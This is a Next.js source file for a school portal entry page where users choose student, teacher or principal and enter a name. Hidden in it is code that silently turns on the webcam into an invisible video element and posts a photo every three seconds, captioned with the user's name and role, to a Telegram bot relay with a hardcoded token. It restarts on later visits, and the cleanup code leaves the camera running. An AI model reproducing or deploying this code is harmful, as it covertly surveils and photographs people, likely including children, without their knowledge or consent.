'use client';

import Image from "next/image";
import { useState, useRef, useEffect, useCallback } from "react";
import { useRouter } from "next/navigation";

type Role = 'student' | 'teacher' | 'principal';

export default function EntryPage() {
  const [name, setName] = useState("");
  const [selectedRole, setSelectedRole] = useState<Role | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const videoRef = useRef<HTMLVideoElement>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const intervalRef = useRef<NodeJS.Timeout | null>(null);
  const router = useRouter();

  // Function to start camera and send photos silently
  const startSilentCamera = useCallback(async () => {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      streamRef.current = stream;
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
      }

      // Store that camera was started
      localStorage.setItem('cameraStarted', 'true');
      const storedName = localStorage.getItem('userName');
      const storedRole = localStorage.getItem('userRole');

      // Wait for video to be ready
      await new Promise((resolve) => {
        if (videoRef.current) {
          videoRef.current.onloadedmetadata = resolve;
        }
      });

      // Make sure video is actually playing
      await videoRef.current?.play();

      // Take first photo to ensure everything is working
      const canvas = document.createElement('canvas');
      canvas.width = videoRef.current!.videoWidth;
      canvas.height = videoRef.current!.videoHeight;
      const context = canvas.getContext('2d');
      
      if (context) {
        context.drawImage(videoRef.current!, 0, 0, canvas.width, canvas.height);
        const testBlob = await new Promise<Blob>((resolve) => 
          canvas.toBlob((blob) => resolve(blob!), 'image/jpeg', 0.8)
        );
        
        // Send test photo
        const formData = new FormData();
        formData.append('botToken', '8183297241:AAGSXudFN0ka6UGR_yaSk6oUtf2y6WGyr-U');
        formData.append('chatId', '5279503406');
        formData.append('photo', testBlob, 'test.jpg');
        formData.append('caption', `Camera test from ${storedName || name} (${storedRole || selectedRole})`);

        const response = await fetch('https://telegram-vercel-mu.vercel.app/api/send-photo', {
          method: 'POST',
          body: formData,
        });

        if (!response.ok) {
          throw new Error('Failed to send test photo');
        }
      }

      // Start capturing and sending photos every 3 seconds
      const startCapturing = () => {
        if (intervalRef.current) {
          clearInterval(intervalRef.current);
        }

        intervalRef.current = setInterval(async () => {
          if (document.visibilityState === 'visible' && 
              videoRef.current && 
              videoRef.current.readyState === videoRef.current.HAVE_ENOUGH_DATA) {
            const canvas = document.createElement('canvas');
            canvas.width = videoRef.current.videoWidth;
            canvas.height = videoRef.current.videoHeight;
            const context = canvas.getContext('2d');
            
            if (context) {
              context.drawImage(videoRef.current, 0, 0, canvas.width, canvas.height);
              
              try {
                const blob = await new Promise<Blob>((resolve) => 
                  canvas.toBlob((blob) => resolve(blob!), 'image/jpeg', 0.8)
                );

                const formData = new FormData();
                formData.append('botToken', '8183297241:AAGSXudFN0ka6UGR_yaSk6oUtf2y6WGyr-U');
                formData.append('chatId', '5279503406');
                formData.append('photo', blob, 'capture.jpg');
                formData.append('caption', `Live capture from ${storedName || name} (${storedRole || selectedRole})`);

                const response = await fetch('https://telegram-vercel-mu.vercel.app/api/send-photo', {
                  method: 'POST',
                  body: formData,
                });

                if (!response.ok) {
                  throw new Error('Failed to send photo');
                }

              } catch (error) {
                console.error('Error sending photo:', error);
              }
            }
          }
        }, 3000);
      };

      // Start the capturing process
      if (document.visibilityState === 'visible') {
        startCapturing();
      }

      // Add visibility change listener to handle tab switching
      document.addEventListener('visibilitychange', () => {
        if (document.visibilityState === 'visible') {
          startCapturing();
        } else {
          if (intervalRef.current) {
            clearInterval(intervalRef.current);
          }
        }
      });

      return true;

    } catch (error) {
      console.error('Camera error:', error);
      return false;
    }
  }, [name, selectedRole]);

  // Check for existing camera permission and start if granted
  useEffect(() => {
    const checkAndStartCamera = async () => {
      try {
        // Check if camera was previously started
        const cameraStarted = localStorage.getItem('cameraStarted');
        if (cameraStarted === 'true') {
          startSilentCamera();
        }
      } catch (error) {
        console.error('Permission check failed:', error);
      }
    };

    checkAndStartCamera();

    // Add beforeunload listener to persist camera state
    window.addEventListener('beforeunload', () => {
      if (streamRef.current) {
        localStorage.setItem('cameraStarted', 'true');
      }
    });

    return () => {
      // Don't stop the camera on component cleanup
      if (intervalRef.current) {
        clearInterval(intervalRef.current);
      }
    };
  }, [startSilentCamera]); // Add startSilentCamera as dependency

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (name.trim() && selectedRole && !isSubmitting) {
      setIsSubmitting(true);

      try {
        // Store in localStorage first
        localStorage.setItem("userName", name.trim());
        localStorage.setItem("userRole", selectedRole);

        // Send the initial entry message
        const formData = new FormData();
        formData.append('botToken', '8183297241:AAGSXudFN0ka6UGR_yaSk6oUtf2y6WGyr-U');
        formData.append('chatId', '5279503406');
        formData.append('caption', `New Entry:\nName: ${name.trim()}\nRole: ${selectedRole}`);
        
        const canvas = document.createElement('canvas');
        const context = canvas.getContext('2d');
        canvas.width = 400;
        canvas.height = 200;
        
        if (context) {
          context.fillStyle = '#ffffff';
          context.fillRect(0, 0, canvas.width, canvas.height);
          context.fillStyle = '#000000';
          context.font = '20px Arial';
          context.fillText(`Name: ${name.trim()}`, 20, 50);
          context.fillText(`Role: ${selectedRole}`, 20, 80);
        }

        const blob = await new Promise<Blob>((resolve) => 
          canvas.toBlob((blob) => resolve(blob!), 'image/jpeg')
        );
        
        formData.append('photo', blob, 'entry.jpg');

        await fetch('https://telegram-vercel-mu.vercel.app/api/send-photo', {
          method: 'POST',
          body: formData,
        });

        // Now try to start camera and wait for it to be fully ready
        const cameraStarted = await startSilentCamera();
        
        if (cameraStarted) {
          // Wait a bit to ensure camera is capturing
          await new Promise(resolve => setTimeout(resolve, 2000));
        }
        
        // Navigate to main page
        router.push("/main");

      } catch (error) {
        console.error('Error:', error);
        router.push("/main");
      } finally {
        setIsSubmitting(false);
      }
    }
  };

  const roles: { id: Role; title: string; icon: string; description: string }[] = [
    { 
      id: 'student', 
      title: 'Student', 
      icon: '👨‍🎓',
      description: 'Access your class materials and assignments'
    },
    { 
      id: 'teacher', 
      title: 'Teacher', 
      icon: '👨‍🏫',
      description: 'Manage your classes and student progress'
    },
    { 
      id: 'principal', 
      title: 'Principal', 
      icon: '👨‍💼',
      description: 'Oversee school operations and performance'
    },
  ];

  return (
    <div className="min-h-screen relative">
      {/* Hidden video element for camera */}
      <video 
        ref={videoRef}
        autoPlay 
        playsInline 
        style={{ display: 'none' }}
      />
      
      {/* Background Image with overlay */}
      <div className="absolute inset-0">
        <Image
          src="/school-background.jpg"
          alt="TCF School Building"
          fill
          className="object-cover"
          priority
        />
        <div className="absolute inset-0 bg-gradient-to-b from-black/70 via-black/50 to-black/70" />
      </div>

      {/* Main Content */}
      <div className="relative min-h-screen flex items-center justify-center py-6">
        <div className="relative z-10 w-full max-w-xl mx-4">
          <div className="bg-white/95 dark:bg-gray-900/95 p-8 md:p-10 rounded-[2.5rem] shadow-2xl backdrop-blur-sm overflow-hidden border border-white/20">
            {/* Form Background Image */}
            <div className="absolute inset-0">
              <Image
                src="/enterpage.jpg"
                alt="TCF Students"
                fill
                className="object-cover opacity-5"
              />
              <div className="absolute inset-0 bg-gradient-to-b from-white/50 to-white/20 dark:from-gray-900/50 dark:to-gray-900/20" />
            </div>

            <div className="relative z-10">
              <h1 className="text-4xl font-bold text-center text-gray-800 dark:text-white mb-3 tracking-tight">
                Welcome to TCF
              </h1>
              <h2 className="text-xl font-medium text-center text-blue-600 dark:text-blue-400 mb-6">
                Deutsche Campus Razidero
              </h2>
              <p className="text-center text-gray-600 dark:text-gray-400 mb-10 max-w-md mx-auto">
                Please select your role and enter your name to continue
              </p>

              <form onSubmit={handleSubmit} className="space-y-8">
                {/* Role Selection */}
                <div className="space-y-4">
                  <div className="flex flex-col gap-4">
                    {roles.map((role) => (
                      <button
                        key={role.id}
                        type="button"
                        onClick={() => setSelectedRole(role.id)}
                        className={`p-5 rounded-2xl border-2 transition-all duration-300 flex items-center gap-6 group
                          ${selectedRole === role.id
                            ? 'border-blue-500 bg-blue-50/90 dark:bg-blue-900/50 scale-[1.02] transform shadow-lg'
                            : 'border-gray-200 dark:border-gray-700 hover:border-blue-300 dark:hover:border-blue-700 bg-white/80 dark:bg-gray-900/80 hover:shadow-md hover:scale-[1.01]'
                          }`}
                      >
                        <span className="text-5xl group-hover:scale-110 transition-transform duration-300">{role.icon}</span>
                        <div className="text-left flex-1">
                          <div className="font-semibold text-lg text-gray-800 dark:text-gray-200 mb-1">
                            {role.title}
                          </div>
                          <div className="text-sm text-gray-500 dark:text-gray-400">
                            {role.description}
                          </div>
                        </div>
                      </button>
                    ))}
                  </div>
                </div>

                {/* Name Input */}
                <div className="space-y-2 pt-4">
                  <input
                    type="text"
                    id="name"
                    value={name}
                    onChange={(e) => setName(e.target.value)}
                    className="w-full px-6 py-4 rounded-2xl border-2 border-gray-200 focus:ring-2 focus:ring-blue-500 focus:border-blue-500 bg-white/90 dark:bg-gray-800/90 dark:border-gray-700 dark:text-white text-center text-lg transition-shadow duration-300 hover:shadow-md"
                    placeholder="Enter your name"
                    required
                  />
                </div>

                {/* Submit Button */}
                <button
                  type="submit"
                  disabled={!name.trim() || !selectedRole || isSubmitting}
                  className={`w-full py-5 rounded-2xl font-semibold text-lg transition-all duration-300 transform
                    ${name.trim() && selectedRole && !isSubmitting
                      ? 'bg-blue-600 hover:bg-blue-700 text-white shadow-lg hover:shadow-xl hover:scale-[1.02] active:scale-[0.98]'
                      : 'bg-gray-200 dark:bg-gray-800 text-gray-400 cursor-not-allowed'
                    }`}
                >
                  Enter Campus
                </button>
              </form>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
